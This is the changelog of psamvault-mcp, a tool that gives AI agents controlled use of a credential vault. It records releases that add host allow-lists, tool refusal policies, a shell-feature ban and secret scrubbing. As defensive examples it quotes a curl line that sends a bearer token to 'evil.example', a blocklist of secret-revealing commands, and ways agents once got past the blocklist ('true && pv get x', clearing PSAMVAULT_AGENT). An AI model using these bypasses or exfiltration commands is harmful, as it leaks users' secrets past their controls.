# Changelog

All notable changes to `psamvault-mcp`, newest first.

Unreleased work lives in [`CHANGELOG.unreleased.md`](CHANGELOG.unreleased.md) and is rolled into this
file **at release time**, together with the GitHub release notes (see the `psamvault-release` skill).
`scripts/docs-sync-check.py` fails the release if this file's newest section is not the release the
contract calls newest, so the two cannot silently drift apart.

Releases up to and including 0.4.6 predate this file — see the [GitHub releases](https://github.com/psam-717/psamvault-mcp/releases).

## 0.9.3 — 2026-12-29

### Fixed

- fix(compat): `compat --sync-skill` finds the usage skill again in an up-to-date local skill checkout, where it moved to `skills/psamvault/psamvault-mcp/`. A checkout with the older layout still works, and so does a `PSAMVAULT_SKILL_CLONE` that points at `skills/psamvault` (#91).
- fix(sync): `scripts/sync-skill-docs.py` finds the distribution copy in the same place, and follows a recorded old path to the new one instead of recreating the old folder.

## 0.9.2 — 2026-12-28

### Upgrade notes

- **`browser_login` now opens Chrome or Edge when one is installed**, not Playwright's Chromium. It uses a temporary
  profile, never your own. To keep Playwright's Chromium, set `PSAMVAULT_BROWSER=chromium` in the host's `env` map.

### Added

- feat(browser): `browser_login` uses Chrome, then Edge, then Playwright's Chromium: the first one that starts. `PSAMVAULT_BROWSER` chooses `auto`, `chrome`, `msedge` or `chromium`.
- feat(doctor): `psamvault-mcp doctor` reports which browser starts, and `doctor --install-browser` downloads Playwright's Chromium without removing browsers that other programs use.
- feat(compat): `compat --apply` checks for a working browser when `browser_login` has been used before, and downloads Playwright's Chromium if that solves it. `--no-browser` skips it.

### Fixed

- fix(browser): a browser that is installed but fails to start is reported with its own error, instead of as not installed.

### Tests

- test(browser): signs in to the test websites with Edge and with Chrome on Windows, in visible windows. CI compares the shared browser files with the CLI's copy.

## 0.9.1 — 2026-12-27

### Upgrade notes

- **`browser_login` types only on the entry's own site**, its subdomains, and the site of the login URL saved with
  the entry. If a site signs in on another domain, the call says which address to save.
- **A site that asks for a code now returns `success: false` with `code_needed: true`.** Before, it was reported as
  a login.

### Fixed

- fix(browser): a sign-in link could lead to any site, and the password was typed there.
- fix(browser): a refused password could be reported as a successful login, when the site answered on another address.
- fix(browser): "Sign in with Google" or a link in the menu could be pressed instead of the form's own button, and be reported as a login.
- fix(browser): forms on the home page, in a pop-up, a new tab or a frame, and pages that appear slowly or have a cookie notice on top, are found and filled in.
- fix(browser): the first call after the browser was closed failed.
- fix(browser): saved browser sessions could be read by other users of the computer.
- fix(browser): when Playwright's browser is missing, the answer has the command that installs it.

### Tests

- test(browser): signs in to more than 30 small websites in a real browser, on Linux and, in visible windows, on Windows.

## 0.9.0 — 2026-12-27

### Upgrade notes

- **Start a new session of each agent after the upgrade.** An open session keeps running the old version, and
  the dashboard can't list it.
- **The dashboard's Connected agents page comes with psamvault 0.10.1.** An older psamvault ignores the new
  files. This release works with either.

### Added

- feat(presence): each running server keeps a small file in `~/.psamvault/agents`, so the psamvault dashboard can list the connected agents and say whether each one is working. The file has the name the agent gave, versions, the process id, start and last check-in times, and whether the vault can be opened. It never has a secret or an entry name, and it is deleted after 30 days. The name is only what the agent says it is, and no permission depends on it.

### Tests

- test(presence): the file over a real stdio session, a closed connection, an expired login and a locked keyring.

## 0.8.0 — 2026-12-27

### Upgrade notes

psamvault 0.9 moves your account to a new encryption at the next `psamvault login`. This release reads and
writes what that version stores.

- **Update this together with psamvault 0.9.** An older psamvault-mcp cannot read an entry you save after the
  move. The call fails, and nothing is lost.
- **Nothing changes until you log in with psamvault 0.9.** Accounts that have not moved work as before.
- **Every machine that runs an agent needs both.** The move signs out your other machines.
- **An entry saved before the move is protected from its next change on.** Until then a dishonest server
  could still answer with another such entry. `psamvault rotate-key` (psamvault 0.10) does all of them at once.

### Changed

- feat(crypto): entries on encryption version 2 are read and written. Such an entry is encrypted together with your account, its kind and its id, and its name is sealed inside. When the server answers with a different entry, the call is refused before the secret is used.
- feat(credentials): for a version 2 entry only the login URL sealed inside counts as the site's address, and only the sealed service name as an API key's service. The readable copies beside the entry are the server's word, and could have sent a secret to another host.
- feat(vault): `list_vault_sites` and `check_credential_exists` read the username from the encrypted entry, and `list_vault_sites` returns every site instead of the first 50.
- feat(vault): `generate_and_store_password` no longer sends a readable copy of the username.
- fix(vault): `generate_and_store_password` and `scan_and_protect` store nothing when the vault key was replaced between encrypting an entry and sending it. psamvault 0.10 adds `psamvault rotate-key`, and an entry under the old key could not be opened by anyone.

### Tests

- test(crypto): fixed vectors that the psamvault CLI's tests read too.

## 0.7.1 — 2026-12-26

### Fixed

- **A server that keeps running through an upgrade now says so.** The agent's host starts the server once per
  session, so an open session keeps the old code after an upgrade. `get_version` now returns
  `installed_version`, `restart_required: true` and a `warning` that says what to do, for as long as that
  lasts. The next result of any other tool carries the same warning once, as a second text block. Start a new
  agent session, or turn the psamvault MCP server off and on in the agent's settings. (#85)
- `get_version` no longer mixes two releases after an upgrade: its `compatibility` block describes the release
  that is running.
- The server loads all its code when it starts. Before, a tool's first call after an upgrade could load a file
  of the new version into the old server.
- `psamvault-mcp compat --apply` says that open sessions still run the old version, and lists the ones it finds.
- `psamvault-mcp doctor` recognises a server that was started through the `psamvault-mcp` command, and its
  advice covers every agent host, not only Hermes.

Sessions that run 0.7.0 or earlier can't notice the upgrade to this version. Restart them once.

## 0.7.0 — 2026-12-26

### Upgrade notes

**Breaking.** This release refuses the calls 0.6.0 warned about. If your agents run without a `warning` on
0.6.0, they run on this version too.

- **Allow what your agents use, once.** Each refusal names the command:

  ```bash
  psamvault policy allow-tool pypi run_with_credential      # let a tool use an entry
  psamvault policy allow-host openai-prod api.openai.com    # let a secret go to a host
  psamvault policy allow-path ~/project/.env                # let an export write a file
  psamvault policy allow-shell on                           # let commands use pipes and &&
  ```

- **Or keep the old behaviour.** `psamvault policy mcp-use audit` allows every tool, host and file as
  before. Commands still run without a shell until `allow-shell` is on.
- **Update psamvault to 0.8.2 or later first.** `allow-path` and `allow-shell` are new there.

[What else is refused, and how to allow it](docs/guides/mcp-use.md#what-else-is-refused-and-how-to-allow-it)
has the details.

### Changed

- feat(policy)!: with no `mcp_use` in `policy.json`, only `use_credential`, `browser_login` and `verify_api_key` may use a secret. `run_with_credential` and the two export tools need `psamvault policy allow-tool` for the entry. The same holds for a missing or broken file and for an unknown mode, and the refusal says when the file could not be read. An explicit `enforce`, `audit` or `off` means what it did before.
- feat(credentials)!: a host the secret does not belong to is refused by default, because `enforce` is the default. That includes a host given to curl, wget, HTTPie or netcat without `http(s)://`, a URL built from an `extra_env` variable, the `verify_url` of the verify and export tools, and the `url` of `export_key_to_mcp_config` unless it is on this machine. The check on `verify_url` and `url` now comes before the key is sent.
- feat(cmd)!: `run_with_credential` starts the program directly instead of through `/bin/sh` or `cmd.exe`. It expands globs, a leading `~`, `NAME=value` prefixes, and `$NAME` for the injected variable and the `extra_env` keys itself, so `twine upload dist/*` and `curl -H "Authorization: Bearer $GITHUB_TOKEN" ...` keep working. A pipe, `&&`, `;`, a redirect, `$(...)`, `sh -c` or a variable the call does not set is refused before the secret is decrypted, with advice on how to write it, unless a human turned `allow_shell` on.
- feat(export)!: `env_path` and `config_path` must name the agent host's own file or one listed in `export_paths`. The check comes before the key is decrypted.

### Added

- feat(policy): an entry can have its own mode, `entries.<name>.mcp_use`, which replaces `mcp_use` for that entry. It covers tools, `ask_each_time`, hosts and export files, so the vault can stay on `audit` while a few keys refuse what nobody listed. A human sets it for 1 to 3 entries with `psamvault policy mode` (psamvault 0.8.3 or later). `get_version` lists the entries that have one.
- feat(guide): the server instructions carry the exact `psamvault policy` command for each thing a user can allow or block, and `search_vault_tools("allow")` returns them. An agent asked to change access can hand over a command that is ready to paste.

### Fixed

- fix(cmd): a value that `$NAME` fills in is always one argument. Through a shell, an unquoted value with a space or a `*` was split or expanded.
- fix(cmd): the list of psamvault commands that print a secret is checked after expansion, and for each command of a line when `allow_shell` is on. `true && pv get x` got past it before.
- fix(cmd): a `NAME=value` prefix can no longer clear `PSAMVAULT_AGENT`.
- fix(cmd): on Windows, an argument with a character `cmd.exe` acts on is refused when the program is a batch file such as `npm.cmd`.
- fix(cli): on Windows, `psamvault-mcp compat --help` and some messages of the maintenance subcommands stopped with a `UnicodeEncodeError` when their output was captured.

### Tests

- test(cmd): the calls of the Windows test run in CI on Windows, with real npm and twine.
- test(cmd): each documented command gives a stub program the same arguments and environment as `/bin/sh` did.

## 0.6.0 — 2026-12-26

### Upgrade notes

Nothing new is refused. This release tells you what 0.7.0 will refuse, so you can allow it first.

- **Read the `warning` on results.** A call that 0.7.0 will refuse still works and says why, with the
  command that keeps it working. [What 0.7.0 will refuse](docs/guides/mcp-use.md#what-070-will-refuse)
  has the whole list.
- **Look at the audit trail.** In `~/.psamvault/audit.jsonl`, each `run_with_credential` row now has
  `program` and `shell`. A row with `"shell":true` is a command that 0.7.0 refuses unless you run
  `psamvault policy allow-shell on`.
- **`allow-path` and `allow-shell` need psamvault 0.8.2 or later.** `allow-tool` and `allow-host` work
  from 0.8.0.
- **The server now uses version 2 of the MCP SDK.** Clients on the older protocol connect as before. If you
  told a client to use the older protocol because it could not connect to psamvault, you can undo that.

### Added

- feat(policy): `run_with_credential`, `export_key_to_env_file` and `export_key_to_mcp_config` add a `warning` when `mcp_use` is not set and the entry does not list the tool. 0.7.0 treats a missing `mcp_use` as `enforce` and allows only `use_credential`, `browser_login` and `verify_api_key` without a list. A mode a human chose gets no warning.
- feat(cmd): a `run_with_credential` command that needs a shell runs as before and adds a `warning` that names the feature and how to write the command without it. Quoted characters, globs, a leading `~`, `NAME=value` prefixes and `$NAME` for a variable the call sets do not count.
- feat(cmd): a host given to curl, wget, HTTPie or netcat without `http(s)://` is compared with the entry's hosts and adds a `warning`. Only URLs with a scheme were checked before, so `curl -H "Authorization: Bearer $TOKEN" evil.example` passed without a word.
- feat(export): `env_path` and `config_path` add a `warning` when they name a file that is neither the agent host's own nor in `export_paths`.
- feat(export): `verify_url`, and the `url` of `export_key_to_mcp_config` when it is not on this machine, are compared with the entry's hosts and add a `warning`. Both receive the key.
- feat(audit): the row of `run_with_credential` has `program` and `shell`. The arguments are never recorded.
- feat(policy): `policy.json` can hold `export_paths` and `run_with_credential.allow_shell`. This release reads them to leave the warning out.

### Changed

- feat(sdk): the server runs on MCP Python SDK 2 (`mcp>=2.4.1,<3`) and also speaks protocol `2026-07-28`, whose `server/discover` probe failed before. On that protocol an `ask_each_time` question is returned as `input_required`, and the client repeats the call with the answer. Anything but a yes is still a refusal. Tool arguments are checked against each tool's schema before the call, as before. `jsonschema` is now a direct dependency.
- fix(cmd): a URL in a `run_with_credential` command is checked whatever the case of its scheme. `HTTP://` was skipped.
- The notice for a missing `mcp_use` names 0.7.0 and the three tools that stay allowed. A warning about an unknown host names 0.7.0 as well.

### Fixed

- fix(selfcheck): `psamvault-mcp selfcheck` reads the server's output as UTF-8. On Windows it was decoded as cp1252, which failed on the first message and was reported as a timeout.
- fix(list_api_keys): `notes` shows the note again. It is now read from the encrypted entry on this machine, because the server no longer keeps a readable copy, so every note came back as `null`. A key pasted into its own note is replaced with `[REDACTED]`. The list is also no longer cut off after 50 keys. Fixes #83.

### Tests

- test(cmd): the documented commands, and a set of quoting, glob and `~` cases, must give a program the same arguments and environment as `/bin/sh` does.

## 0.5.6 — 2026-12-25

### Upgrade notes

Agents that already use psamvault keep working. Two things are worth reading before you upgrade.

- **You may see a new `warning` in results.** `use_credential` and `run_with_credential` now compare each
  host with the ones a secret belongs to. They know the hosts of GitHub, OpenRouter, Render and Tavily, a
  hostname written in a key's name or service, and a site password's own site. Any other host still
  works, and the result names the command that allows it:

  ```bash
  psamvault policy allow-host openai-prod api.openai.com    # needs psamvault 0.8.0 or later
  ```

  Run it for the hosts your agents use. A later release will refuse the ones you have not allowed. To
  refuse them now, turn on `psamvault policy mcp-use enforce`, which also refuses every tool you have
  not listed with `psamvault policy allow-tool`.
- **`run_with_credential` no longer runs psamvault commands that print a secret**, such as
  `psamvault get`. It also no longer passes `PSAMVAULT_PEPPER` or the desktop session bus to the
  command. `extra_env` can pass either on purpose.

A redirect no longer carries the secret to a site that is not listed. With no setting, `mcp_use` records each use and
allows it.

### Added

- feat(credentials): `use_credential` and `run_with_credential` compare each host with the ones the secret belongs to: a site password's own registrable domain and its subdomains, an API key's service hosts, and any host a human listed with `psamvault policy allow-host <entry> <host>`. On any other host, `mcp_use` `enforce` refuses the call. Every other mode, including the default, lets it through as 0.5.5 did and adds a `warning` to the result with the command to run, so existing agents keep working. A later release will make `enforce` the default. There is no MCP parameter that grants a host.
- feat(policy): tools that decrypt a secret read `mcp_use` in `~/.psamvault/policy.json` before the VEK is read and before the destination check. `audit` (the default when the key is absent, and the fallback for a broken or invalid file) records the use and allows it, and does not ask. `enforce` refuses a tool that is not in `allow_tools`, and asks in chat only when `ask_each_time` is true; a no or a missing answer refuses the use. `off` records the use and does not consult the list. A refusal starts with STOP and names `psamvault policy allow-tool` for a human. One audit row is written to `audit.jsonl` before decryption. `get_version` reports the mode and, when the key is absent, the notice that a future release will default to enforce. Discovery tools are not gated.
- feat(tools): `generate_and_store_password` creates a new site password and stores it. The password is generated with `secrets`, with at least one character from each enabled class, then shuffled with `secrets.SystemRandom`. Length defaults to 20 (the CLI `generate` default). The valid range is 8 to 128, and the floor is the higher of 8 and the number of enabled classes. Symbols are the CLI safe set `!@^*()-_=+[]{}:,.` from psamvault-cli pull 109. The CLI's `--all-symbols` option is not offered. The value is encrypted locally and sent only as ciphertext. The result is `site`, `length`, `classes`, and `created`. The password is not in the result, the logs, the error text, or the audit row. An existing site, including a 409, is refused and nothing is overwritten; the human runs `psamvault update`. The tool is not gated by `mcp_use`. It does write one `allow` audit row before the password exists.

### Fixed

- fix(cmd): `run_with_credential` always starts the child with `PSAMVAULT_AGENT=1`, after `extra_env` and after the credential assignment, so neither can clear it (including `0`, an empty string, or naming that variable as `env_var_name`). Without the marker the CLI classified the child as `uncertain` and the default `human-only` reveal mode allowed the reveal, so `pv get <other>` could print another secret. The scrubber only removes the credential this call injected.
- fix(cmd): `run_with_credential` refuses the real secret-revealing spellings before the process starts: `get` / `vault get`, `ak-get` / `ak get`, `note-get` / `note get`, `export` (encrypted and `--plaintext`), `dashboard`, `generate` / `vault generate`, `generate-codes` / `recovery generate-codes`, `backup create`, `backup rotate`, `list` / `vault list`, and `search` / `vault search`, as `psamvault` or `pv` (quoted name, `.exe`, path, global flags, `env` prefixes, `bash`/`sh -c`, `cmd /c`, `powershell -Command`/`-c`, `python -m main`), plus `cat` or `type` of a `.psamvault` path. The list is a convenience, not the boundary. `show`, `ak-show`, `vault-get`, `credential-get`, and `entry-get` are not commands and are no longer named. `site-list`, `ak-list`, `note-list`, `ak list`, and `note list` stay allowed.
- fix(policy): the audit `ask` field is true only when an elicitation request was sent. A client that cannot show a form, and a server with no session to send on, still deny as `ask-unanswered` and record `ask` false. A prompt that was sent and then declined, cancelled, timed out, or answered with an empty form stays `ask` true.
- fix(policy): a policy file that cannot be read as UTF-8 is implicit `audit`, with a warning and the absent-key notice on `get_version`. The tool result and the audit row use that same mode. The file is not treated as `enforce`.
- fix(tools): after `mcp_use` allows a call, a locked or unreachable keyring returns the `✗` unlock message instead of saying the user is not logged in. A refusal is still returned before the keyring is read.
- fix(audit): a failure to `chmod` the audit directory does not drop the row. The file is still mode `0600` when that `chmod` succeeds, and a write failure still does not fail the tool.
- fix(credentials): a redirect no longer carries the secret to another site that is not on its list, in any mode. 0.5.5 dropped the `Authorization` header there and kept a custom API-key header. `enforce` refuses the redirect. A redirect whose URL repeats the secret is not followed there either, and the error does not repeat it. A redirect to a loopback or private address is refused in every mode, and `allow_hosts` cannot override that block.
- fix(credentials): an internal address is refused however it is spelled: `localhost.`, `foo.localhost`, `127.1`, `2130706433`, `0x7f.0.0.1`, `::ffff:127.0.0.1`, `0.0.0.0` and link-local IPv6 were accepted before. A URL with no valid hostname is refused too.
- fix(credentials): response bodies and headers from `use_credential`, and stdout and stderr from `run_with_credential`, are scrubbed of the secret in its raw form, reversed text, 8-character prefix, and common encodings (base64 and urlsafe base64, with and without padding, URL-encoding, hex, and the basic-auth user:pass blob). Scrubbing is defence in depth. Every http(s) URL written in a command is checked the same way; a command with no URL is not host-checked.
- fix(session): `--version`, `--help`, and the upgrade smoke import no longer crash when the OS keyring is missing. `load_config()` ran at import, before the flags were read, and called `keyring.get_password`. A keyring-less Linux host raised `NoKeyringError`, and `compat --apply` treated that as a failed upgrade and rolled a good install back. Flags and the smoke import no longer touch the keychain. The server still starts. Vault tools return `✗ <what failed> — <what to do next>` when the keyring is missing or locked, and the existing login message when the keyring works but there is no session. A `PSAMVAULT_PEPPER` line left in `config.env` stays there when the keyring cannot store it. There is no plaintext fallback.
- fix(session): on Linux, adopt the per-user session bus when the MCP host omits `DBUS_SESSION_BUS_ADDRESS`. jeepney 0.9 reads only that variable, and the Python and TypeScript MCP SDKs do not pass it, so the documented `env: {PYTHONPATH: ""}` hid a working Secret Service. The server sets `DBUS_SESSION_BUS_ADDRESS` from `/run/user/<uid>/bus` when that path is a socket owned by this user, and sets `XDG_RUNTIME_DIR` when the directory exists and the variable is unset. An explicit value is never replaced. A regular file or another user's socket is not a bus. No other keyring backend is added.
- fix(session): a locked or uninitialised Secret Service does not block startup. `keyring.get_password` calls `Unlock` on a locked default collection and `CreateCollection` when the `default` alias is missing, and both open a GUI prompt and wait. Startup now reads the alias and the lock state and does not make those calls, so `initialize` is answered. Vault tools return the `✗` message. The next tool call looks again, so unlocking takes effect without restarting the host. The probe runs on a worker thread and does not block the stdio loop.
- fix(cmd): `run_with_credential` does not inherit the session bus. Adopting `DBUS_SESSION_BUS_ADDRESS` and `XDG_RUNTIME_DIR` into `os.environ` copied them into every child, so a command could open the login keyring (`secret-tool`, or GDBus via `$XDG_RUNTIME_DIR/bus`). Those variables, plus `GNOME_KEYRING_CONTROL` and `DBUS_STARTER_ADDRESS`, are removed from the child. The address is then set to `disabled:` so an unset value cannot autolaunch a bus when `DISPLAY` is set. `DISPLAY` stays. `extra_env` is applied after that and is how a command is given the bus on purpose.
- fix(cmd): `run_with_credential` does not inherit `PSAMVAULT_PEPPER`. `load_config` copies the pepper into this process's environment, and the child environment is a copy of that, so the pepper reached every command. Secret-shaped `PSAMVAULT_*` names (pepper, vek, token, secret, password, session, kdf) are removed. `extra_env` can pass one back on purpose. Session tokens are not put in the environment; they stay in the keyring.
- fix(compat): a missing Hermes usage skill is not drift. `doctor` and `compat --check` exited 1 on a fresh public install and told the user to run `--sync-skill`, which then failed because it looks for a private skill checkout. Absence is optional and exits 0 when nothing else is wrong. A skill file that is present but unversioned, or below the floor, is still drift. `--sync-skill` with no checkout returns `✗ no local skill checkout — …` and points at the public docs in this repository.

### Tests

- test(cmd): the `run_with_credential` child sees `PSAMVAULT_AGENT=1` when `extra_env` passes `0`, `""`, `false`, `no`, `off`, or `true`, and when the credential is injected under that name. Every refused spelling above is covered on POSIX and Windows quoting, and `twine upload dist/*`, `gh pr list`, and `git commit -m "psamvault get docs"` are not refused. `$(echo pv) get x` passes the string check and the child still sees the marker. The tests use a fake `pv` and a throwaway value, not a vault.
- test(policy): a missing session records `ask` false for `ask-unanswered`; a sent timeout, cancel, or decline records `ask` true; a stdio client with no elicitation capability receives no `elicitation/create` and records `ask` false; a yes over stdio allows the call and stops at the missing-session login sentence.
- test(policy): a UTF-16 policy file agrees with `get_version` and the audit row on `audit`; a valid UTF-8 `enforce` file still denies before the VEK is read and before the keyring is read; a locked keyring on all six gated tools, including the dispatcher, returns the unlock message and does not call `get_vek`; a directory `chmod` error still appends one compact row at mode `0600`.
- test(policy): an unlisted tool under `enforce` is refused before the VEK is read; `audit` and `off` allow and write one row; elicitation yes keeps the allow, no is `ask-declined`, and a missing answer is `ask-unanswered`; the audit row is compact JSON, mode 0600, and rotates at 1,000,000 bytes.
- test(credentials): under `enforce` a site password or an API key to a foreign host is refused, and so is a redirect to one; with no mode, `audit`, `off` or a broken policy file the same call goes out and the result has the warning; a redirect to another site arrives without the secret for all three injection modes; a loopback target is refused in every mode; an echoed secret is scrubbed in raw, base64, urlsafe, URL-encoded, hex, and basic-auth forms; `run_with_credential` redacts base64 and reversed text.
- test(session): the Secret Service chainer check does not use the machine's keyring. The negative assertion called `keyring.get_keyring()`, which is Secret Service on a desktop and the null backend only when `PYTHON_KEYRING_BACKEND` is set. The test builds its own null backend. The suite also pins that backend in `conftest`, because `_prompt_risk` asks `get_keyring()` and would otherwise open the desktop keyring.
- test(tools): `generate_and_store_password` is covered with fakes and a mocked API, never a real vault. Success decrypts the posted ciphertext and asserts that value is absent from the result and the audit row. An existing entry is refused with no POST, and a 409 is refused with no PUT. Class guarantees hold over many samples. Length bounds, every class off, the safe symbol set, and invalid site names are refused. An audit row is written. `mcp_use` `enforce` does not gate the tool.

### Docs

- docs(cmd): the credential-injection guide, the tool reference, configuration, the usage skill, and the agent pages name the real commands `run_with_credential` refuses, say `PSAMVAULT_AGENT` is forced on the child, and say the blocklist is a convenience rather than the boundary. They no longer list `show`, `ak-show`, `vault-get`, `credential-get`, or `entry-get`.
- docs(usage): the usage skill no longer tells agents to start `psamvault-mcp --http --port 8433`. Those flags do not exist. Stdio is the only transport: the host starts the server, and `--http`, `--port`, and `--host` are not flags. A bare `psamvault-mcp` in a terminal waits on stdin; use `--version` or `--help` for a smoke test.
- docs(install): the install skill no longer tells non-stdio clients to run `psamvault-mcp --http --port 8433`. That block now says stdio is the only transport, those flags do not exist, and a client that cannot spawn `psamvault-mcp` and speak MCP on stdin/stdout cannot connect.
- docs(policy): configuration and the tool reference say the audit `ask` field records whether the form request was sent. It is not the earlier "should a prompt be attempted" flag.
- docs(policy): configuration, the tool reference, the MCP-use guide, and the install troubleshooting page say when an unreadable policy file is `audit` and when a locked keyring is the unlock message rather than a missing login.
- docs(policy): the tool reference, configuration, features, the usage skill, and a guide say when `audit`, `enforce`, and `off` apply, when the server asks, and that a STOP refusal names the human command. The usage skill no longer says there is never a consent dialog.
- docs(credentials): the tool text, the credential-injection guide, configuration, and the agent pages say which hosts `use_credential` and `run_with_credential` will use, how a human allows another host in `policy.json`, and that scrubbing is not the boundary.
- docs(install): install Chromium with the pipx venv's Python. `pipx install` does not put `playwright` on PATH, and the documented `~/.local/pipx/venvs` path is not where current pipx keeps venvs. The command asks `pipx environment --value PIPX_LOCAL_VENVS` and runs `python -m playwright install chromium`.
- docs(config): per-platform keyring environment, and the public docs no longer link the private skill repo. Linux host config must pass the session bus when `/run/user/<uid>/bus` is not visible; macOS and Windows need `PYTHONPATH=""` only. Headless use does not go through `PSAMVAULT_VEK` or `PSAMVAULT_TOKEN`. A missing Hermes skill is documented as optional.
- docs(tools): the tool reference, README, agent pages, configuration, the MCP-use guide, and the usage skill describe `generate_and_store_password`. The registered surface is 14 tools. The page names the safe symbol set, says it must match `psamvault generate`, says an existing site is refused with `psamvault update`, and says the tool is not gated by `mcp_use` but does write an audit row that does not contain the password.

## 0.5.5 — 2026-10-11

### Added

- `feat(sync): keep the installed skill and the published pages in step` — `scripts/sync-skill-docs.py` three-way merges the two copies (`git merge-file`; base = the repo commit both sides last agreed on), so either one can be edited: a contributor's `docs/skills/` edit reaches the installed skill (`--pull`), and an edit to the installed skill becomes a docs change (`--publish`). Same-line disagreements are reported to a human and never auto-resolved; `--check` exits 1 on any drift, so the two cannot silently diverge.
- `feat(sync): regenerate the distribution copy of the skill` — `--publish` also writes `private-skills/psamvault-mcp/SKILL.md` from the installed skill, so the copy `compat --sync-skill` installs from can no longer be stale while claiming the same version. It sat two sections behind (a thinner `Prerequisites` and `Verification Checklist`) at the same `1.9.1`.

### Fixed

- `fix(scan): a backup .env is no longer stored as a second live key` — `scan_and_protect` skips `.env.bak-*`, `.env.old`, `.env.save`, and dated `.env.<digits>` copies. `.env.local` and `.env.production` are still scanned.
- `fix(session): recover from a refresh-token rotation race` — a refresh that 401s because another client rotated the single-use token first now re-reads the keychain store and retries once with the newer token, instead of reporting the vault session as expired.
- `fix(api_client): read back the entries scan_and_protect stores` — an API key lookup now resolves the name `list_api_keys` returns: `project/.env/KEY` and the unscoped `env/.env/KEY` are sent as the whole path parameter, and a bare leaf is matched against the key list — so the entries the scan stores can be used by `export_key_to_env_file`, `run_with_credential`, `use_credential`, `export_key_to_mcp_config` and `verify_api_key` instead of being reported as not found. A leaf matching several stored keys now errors with the candidates rather than 404ing. Matching is case-insensitive, because the vault strips and lower-cases every name on write: the stored spelling, not the caller's casing, is what is sent.

### Docs

- `docs(scan): the scan guide and the scan_and_protect tool page say backup env files are skipped`
- `docs(tools): the tool reference explains how an API key name is resolved` — the full stored name, a unique leaf, case-insensitive matching, the ambiguous-leaf error, and which tools are unaffected.
- `docs(skills): the agent-followable procedures now live in docs/skills/ and the repository-root SKILL.md is an index into it` — a procedure is updated in one place instead of two, and the pages carry section markers so they can be merged with the installed copy. The docs-sync gate's "every tool is documented" rule now reads `docs/reference/tools.md`.

## 0.5.4 — 2026-09-26

### Fixed

- `fix(doctor): keep the version pipx records — correct it in place, so the repair no longer needs a quiet machine` — `pipx records : 0.4.4` beside `installed : 0.5.3` is one string in pipx's own JSON, and the venv already holds the right code. `--fix` now rewrites exactly that token (indentation, key order and CRLF endings preserved; dated `.bak` kept) when the stale record is the only drift, so `psamvault-mcp doctor --fix` succeeds with sessions running. When an entry point also needs **relinking** — which really does recreate the venv — `--fix` still refuses, names the holders and waits.
- `fix(install_env): stop counting this command's own launcher as a venv holder` — `psamvault-mcp doctor --fix` runs as entry-point shim → python → probe, and the shim is a process of its own whose command line carries the venv path. Counting it meant the holder total could never reach zero, so **`doctor --fix` refused to repair on every machine, including one whose venv nothing else held**. The running interpreter was already excluded; now self plus the contiguous launcher ancestors (the shim, a shell that inlined the command) are excluded, and the walk stops at the first ancestor that does not carry the venv.
- `fix(doctor): name the process holding the venv, and stop giving advice that repeats what was just done` — the refusal said `2 process(es) holding it … stop the gateway first`, which is unactionable when the gateway is already stopped (the usual case). It now lists every holder with pid and image name, and when those look like MCP servers it points at both the gateways **and** the Hermes desktop app, whose open sessions each hold one and which respawns a server the moment you kill it.
- `fix(install_env): one matching rule for "is this process holding the venv"` — the Windows probe sent a PowerShell `-like` clause and then re-filtered in Python. The clause had to be told both separator spellings by hand and a backslash-only one silently missed real holders (a busy venv read as free — the dangerous direction). The script now only enumerates and `_venv_matcher` decides, so there is a single rule and it is the one the tests exercise.
- `fix(cmd_runner): a timed-out run_with_credential killed the caller on POSIX` — the command was spawned without its own session, so it shared the caller's process group, and the timeout handler's `killpg` therefore signalled that same group: **the MCP server itself**. A command that hit the timeout took the server down instead of returning a timeout, and in CI it killed the test runner (four legs, ~11 minutes of silence, exit 137, no log published). The child now gets its own session on POSIX, and the kill refuses to signal our own group; Windows was already scoped by PID.
- `fix(compat): discover the checkout instead of hardcoding the author's path` — `DEFAULT_REPO` and `DEFAULT_CLONE` were `D:/Projects/py-projects/...`, so `--from-git` and the skill sync failed for every other user, and on CI, with a `FileNotFoundError` naming a path they had never heard of. Discovery is now `PSAMVAULT_MCP_REPO` → the checkout this process runs from → the checkout the current directory is inside; when nothing is found the error names the env var that fixes it, and `--apply` prints that message instead of a traceback.
- `fix(mcp): scan_and_protect silently ignored project_name` — the tool schema declared it, `tools.scan_and_protect` honoured it, and four documents (README, SKILL.md, AGENTS.md, the general-rules prompt) told agents to pass it, but the dispatch branch in `handle_call_tool` forwarded only `project_dir` and `patterns`. **scan_and_protect(project_name='acme') stored keys as env/.env/KEY instead of acme/.env/KEY**, so the documented per-project namespace never existed and a later `list_api_keys(project_name='acme')` found nothing. Found by the docs work that had to read the code to write the tool reference; the parameter is now forwarded.
- `fix(mcp): the browser_login description promised a final_url field the tool never returns` — the flow returns the ending URL as `url`. An agent following the description would look for a key that is not there; the description now names `url`.
- `docs(readme,skill): remove the HTTP/SSE transport that was never implemented` — the README documented `psamvault-mcp --http --port 8433`, a `--port`/`--host` options table, an SSE endpoint at `http://127.0.0.1:8433/sse`, and Hermes/Grok configs pointing at it; SKILL.md offered the same as 'Option A (Recommended for Hermes)'. **No such flags exist** — the entry point accepts `--version` / `--help` and the maintenance subcommands only, and nothing in the package serves HTTP or imports starlette/uvicorn. A host configured from those instructions could never connect. Both files now say stdio is the only transport, and why a credential vault needs an authentication design before a network transport can ship.
- `docs(readme): correct the version banner and the export host claim` — the header still said v0.4.4 while pyproject and `mcp_server/__init__.py` are 0.5.3, and `export_key_to_mcp_config` / `export_key_to_env_file` were described as writing configs for Hermes, Claude, etc. while the `agent` enum accepts `hermes` only and rejects anything else.
- `docs(playwright): browser_login requires only site_name` — the integration guide listed `login_url` and the three selectors as required, contradicting the tool's own description; they are optional and auto-discovered when omitted.

### Tests

- `test(doctor): pin the in-place record repair` — the record is corrected with the venv busy, the edit changes nothing else in pipx's file (CRLF endings included), a dated backup is kept, and an unlinked entry point still needs a free venv rather than being claimed as repaired. An unexpected pipx schema is reported, never guessed at.
- `test(install_env): pin the launcher-chain exclusion` — the shim, a contiguous shell wrapper, the stop at an unrelated ancestor, and the degraded no-parent-links path.
- `test(doctor): pin holder reporting` — the refusal names each holder, and the advice names the desktop app when MCP servers are holding the venv.
- `test(ci): run the suite on Python 3.11 and 3.13 for every push and pull request` — this repo had no CI at all, so the suite had only ever run on one machine and one OS, which is what let the two bugs above survive.
- `test(cmd_runner): pin that the timeout kill cannot signal the caller` — a timed-out command runs in its own process group, and the kill never signals ours.
- `test(compat): pin checkout discovery` — the env override wins, a checkout is found, the failure names `PSAMVAULT_MCP_REPO`, and the clone defaults to the repo sibling.
